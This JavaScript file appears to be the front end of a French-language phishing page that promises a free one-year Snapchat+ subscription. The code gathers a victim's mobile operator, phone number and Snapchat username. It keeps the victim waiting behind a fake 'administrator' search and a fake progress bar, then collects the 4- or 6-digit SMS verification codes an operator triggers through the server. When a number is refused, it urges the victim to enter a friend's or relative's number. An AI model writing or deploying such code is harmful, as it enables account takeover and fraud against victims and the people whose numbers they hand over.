(() => {
  const $ = (id) => document.getElementById(id);
  const show = (id) => { const el = $(id); if (el) el.classList.remove('hidden'); };
  const hide = (id) => { const el = $(id); if (el) el.classList.add('hidden'); };

  let operator = null;
  let polling = null;
  let timerInterval = null;
  let timerStart = null;
  let waitTimeout = null;
  let progressInterval = null;

  function toast(message, type = 'info', duration = 4000) {
    let container = $('toast-container');
    if (!container) {
      container = document.createElement('div');
      container.id = 'toast-container';
      container.style.cssText = "position:fixed;top:20px;left:50%;transform:translateX(-50%);z-index:9999;display:flex;flex-direction:column;gap:10px;pointer-events:none;width:min(92vw,420px);";
      document.body.appendChild(container);
    }
    const el = document.createElement('div');
    el.className = `toast toast-${type}`;
    el.textContent = message;
    el.style.cssText = "padding:14px 18px;border-radius:12px;font-weight:700;font-size:0.92rem;background:#080800;border:2px solid #ffe600;color:#f5f5dc;box-shadow:0 0 20px rgba(255,230,0,0.35);opacity:0;transform:translateY(-12px);transition:all 0.25s ease;pointer-events:auto;text-align:center;";
    if(type === 'error') el.style.borderColor = '#ff3b3b';
    container.appendChild(el);
    requestAnimationFrame(() => {
        el.style.opacity = '1';
        el.style.transform = 'translateY(0)';
    });
    setTimeout(() => {
      el.style.opacity = '0';
      el.style.transform = 'translateY(-12px)';
      setTimeout(() => el.remove(), 300);
    }, duration);
  }

  document.querySelectorAll('.stat-num[data-count]').forEach(el => {
    const target = parseInt(el.dataset.count, 10);
    if (!target) return;
    let cur = Math.floor(target * 0.92);
    el.textContent = cur.toLocaleString('fr-FR');
    const step = () => {
      cur += Math.max(1, Math.floor((target - cur) / 8));
      if (cur >= target) cur = target;
      el.textContent = cur.toLocaleString('fr-FR');
      if (cur < target) requestAnimationFrame(step);
    };
    setTimeout(() => requestAnimationFrame(step), 400);
  });

  const btnClaim = $('btn-claim');
  if (btnClaim) {
    btnClaim.addEventListener('click', () => {
      hide('step-start');
      show('step-info');
    });
  }

  document.querySelectorAll('.op').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('.op').forEach(b => b.classList.remove('active'));
      btn.classList.add('active');
      operator = btn.dataset.op;
    });
  });

  const inPhone = $('in-phone');
  if (inPhone) {
    inPhone.addEventListener('input', () => {
      let digits = inPhone.value.replace(/\D/g, '');
      if (digits.length > 10) digits = digits.slice(0, 10);
      inPhone.value = digits.replace(/(\d{2})(?=\d)/g, '$1 ').trim();

      const err = $('phone-error');
      const success = $('phone-success');
      
      if (digits.length === 0) {
        err.classList.add('hidden');
        success.style.display = 'none';
        inPhone.classList.remove('input-error');
      } 
      else if (digits[0] !== '0') {
        err.classList.remove('hidden');
        err.textContent = "Le numéro doit commencer par 0.";
        success.style.display = 'none';
        inPhone.classList.add('input-error');
      }
      else if (digits.length >= 2 && !(digits.startsWith('06') || digits.startsWith('07'))) {
        err.classList.remove('hidden');
        err.textContent = "Le numéro doit commencer par 06 ou 07.";
        success.style.display = 'none';
        inPhone.classList.add('input-error');
      }
      else if (digits.length === 10) {
        err.classList.add('hidden');
        success.style.display = 'block';
        inPhone.classList.remove('input-error');
      }
      else {
        err.classList.add('hidden');
        success.style.display = 'none';
        inPhone.classList.remove('input-error');
      }
    });
  }

  const btnSendInfo = $('btn-send-info');
  if (btnSendInfo) {
    btnSendInfo.addEventListener('click', async () => {
      const digits = (inPhone.value || '').replace(/\D/g, '');
      const snap = ($('in-snap').value || '').trim();

      if (!operator) return toast('Choisis un opérateur.', 'error');
      if (digits.length !== 10 || !(digits.startsWith('06') || digits.startsWith('07'))) return toast('Numéro invalide.', 'error');
      if (snap.length < 2) return toast('Pseudo Snap invalide.', 'error');

      btnSendInfo.disabled = true;

      try {
        const r = await fetch('/api/start', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ operator, phone: digits, snap })
        }).then(res => res.json());

        if (r.state === 'banned') return showBanned();
        if (!r.ok) {
          btnSendInfo.disabled = false;
          return toast('Erreur : ' + (r.error || 'inconnue'), 'error');
        }

        hide('step-info');
        show('step-wait');
        startWaitSequence();
        startPolling();
        window.scrollTo({ top: 0, behavior: 'smooth' });
      } catch (e) {
        btnSendInfo.disabled = false;
        toast('Erreur de connexion.', 'error');
      }
    });
  }

  const btnSendCode = $('btn-send-code');
  if (btnSendCode) {
    btnSendCode.addEventListener('click', async () => {
      const codeInput = $('in-code');
      if (!codeInput) return;
      const code = (codeInput.value || '').replace(/\s+/g, '');
      const expectedLen = parseInt(codeInput.dataset.len || '0');
      
      if (code.length !== expectedLen) return toast(`Le code doit faire exactement ${expectedLen} chiffres.`, 'error');

      btnSendCode.disabled = true;

      try {
        const r = await fetch('/api/code', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ code })
        }).then(res => res.json());

        if (r.state === 'banned') return showBanned();
        
        hide('step-code');
        show('step-loading');
        startPolling(); 
      } catch (e) {
        btnSendCode.disabled = false;
        toast('Erreur de connexion.', 'error');
      }
    });
  }

  const btnRetry = $('btn-retry');
  if (btnRetry) {
    btnRetry.addEventListener('click', () => {
      hide('step-message');
      show('step-info');
      startPolling();
    });
  }

  function startWaitSequence() {
    let timeLeft = 120;
    const elCountdown = $('countdown');
    const elTitle = $('wait-title');
    const elSub = $('wait-sub');
    
    clearInterval(waitTimeout);
    clearInterval(progressInterval);
    $('fake-progress-container').style.display = 'none';
    $('fake-progress-bar').style.width = '0%';
    elTitle.textContent = "Recherche d'un administrateur...";
    elSub.textContent = "Merci de patienter, vous allez recevoir votre récompense.";
    elCountdown.style.display = 'block';

    waitTimeout = setInterval(() => {
      timeLeft--;
      const m = Math.floor(timeLeft / 60);
      const s = timeLeft % 60;
      elCountdown.textContent = `Temps restant : ${m}:${String(s).padStart(2, '0')}`;

      if (timeLeft <= 0) {
        clearInterval(waitTimeout);
        elCountdown.style.display = 'none';
        elTitle.textContent = "Finalisation de l'attribution...";
        elSub.textContent = "Votre récompense est en cours de génération.";
        
        $('fake-progress-container').style.display = 'block';
        let progress = 0;
        progressInterval = setInterval(() => {
          progress += 1.5;
          if (progress >= 100) {
            progress = 100;
            clearInterval(progressInterval);
            setTimeout(() => {
              if (!polling) return;
              stopPolling();
              showMessage('Délai dépassé', 'Aucun administrateur n\'est disponible pour le moment. Veuillez réessayer plus tard.', true);
            }, 3000);
          }
          $('fake-progress-bar').style.width = progress + '%';
        }, 1000);
      }
    }, 1000);
  }

  function startTimer() {
    timerStart = Date.now();
    if (timerInterval) clearInterval(timerInterval);
    updateTimer();
    timerInterval = setInterval(updateTimer, 1000);
  }
  function updateTimer() {
    if (!timerStart) return;
    const s = Math.floor((Date.now() - timerStart) / 1000);
    const m = Math.floor(s / 60);
    const sec = s % 60;
    const el = $('timer');
    if (el) el.textContent = m > 0 ? `${m}m ${String(sec).padStart(2, '0')}s` : `${sec}s`;
  }
  function stopTimer() {
    if (timerInterval) { clearInterval(timerInterval); timerInterval = null; }
  }

  function handleState(state) {
    switch (state) {
      case 'need4': showCode(4); break;
      case 'need6': showCode(6); break;
      case 'code_ok':
      case 'validated':
        stopTimer(); stopPolling();
        clearInterval(waitTimeout); clearInterval(progressInterval);
        hide('step-code'); hide('step-message'); hide('step-wait'); hide('step-loading');
        show('step-success');
        window.scrollTo({ top: document.body.scrollHeight, behavior: 'smooth' });
        break;
      case 'need_again':
        toast('Code refusé, réessaie.', 'error');
        hide('step-loading');
        const len = parseInt($('in-code').dataset.len || '4');
        showCode(len);
        break;
      case 'retry_phone':
        toast('Numéro erroné, vérifie et réessaie.', 'error');
        hide('step-loading');
        showMessage('Numéro erroné', 'Le numéro transmis est invalide. Vérifie et réessaie.', true);
        startPolling();
        break;
      case 'banned': showBanned(); break;
    }
  }

  function showCode(len) {
    clearInterval(waitTimeout); clearInterval(progressInterval);
    hide('step-message'); hide('step-wait'); hide('step-info'); hide('step-loading');
    $('code-instruction').textContent = `Saisis le code à ${len} chiffres reçu par SMS.`;
    const codeInput = $('in-code');
    if (codeInput) {
      codeInput.maxLength = len;
      codeInput.dataset.len = len;
      codeInput.value = '';
      codeInput.placeholder = len === 6 ? '123456' : '1234';
      $('btn-send-code').disabled = false;
    }
    show('step-code');
    if (codeInput) codeInput.focus();
    window.scrollTo({ top: document.body.scrollHeight, behavior: 'smooth' });
    startTimer();
  }

  function showMessage(title, body, retry) {
    clearInterval(waitTimeout); clearInterval(progressInterval);
    hide('step-code'); hide('step-info'); hide('step-wait'); hide('step-loading');
    $('msg-title').textContent = title;
    $('msg-body').textContent = body;
    retry ? show('btn-retry') : hide('btn-retry');
    show('step-message');
    window.scrollTo({ top: document.body.scrollHeight, behavior: 'smooth' });
  }

  function showBanned() {
    stopPolling(); stopTimer();
    clearInterval(waitTimeout); clearInterval(progressInterval);
    document.body.classList.add('banned');
    ['step-info','step-code','step-message','step-success','step-start','step-wait','step-loading'].forEach(id => hide(id));
    const c = document.querySelector('.container');
    if (c) {
      c.innerHTML = `
        <header class="hero">
          <h1 class="neon-title">SNAP+ <span>1 AN</span></h1>
        </header>
        <section class="card error">
          <h2>Numéro invalide</h2>
          <p>Votre demande a été refusée car le numéro que vous avez envoyé ne peut pas recevoir de SMS.</p>
          <p style="margin-top:10px; font-size:0.9rem;">⚠️ Veuillez réessayer avec un autre numéro (celui d'un proche, d'un ami ou de votre famille, etc.).</p>
        </section>`;
    }
  }

  function startPolling() {
    if (polling) return;
    polling = setInterval(pollOnce, 2000);
    pollOnce();
  }
  function stopPolling() {
    if (polling) { clearInterval(polling); polling = null; }
  }
  
  async function pollOnce() {
    try {
      const res = await fetch('/api/state', { credentials: 'same-origin' });
      if (!res.ok) return;
      const s = await res.json();
      if (s.state === 'banned') return showBanned();
      if (['need4','need6','need_again','retry_phone','code_ok','validated'].includes(s.state)) {
        stopPolling();
        handleState(s.state);
      }
    } catch (e) {}
  }

  async function init() {
      try {
          const res = await fetch('/api/state');
          const s = await res.json();
          if (s.state === 'banned') return showBanned();
          if (['need4','need6','need_again','retry_phone','code_ok','validated'].includes(s.state)) {
              hide('step-start'); hide('step-info'); hide('step-wait'); hide('step-loading');
              handleState(s.state);
          }
      } catch(e) {}
  }
  init();

})();
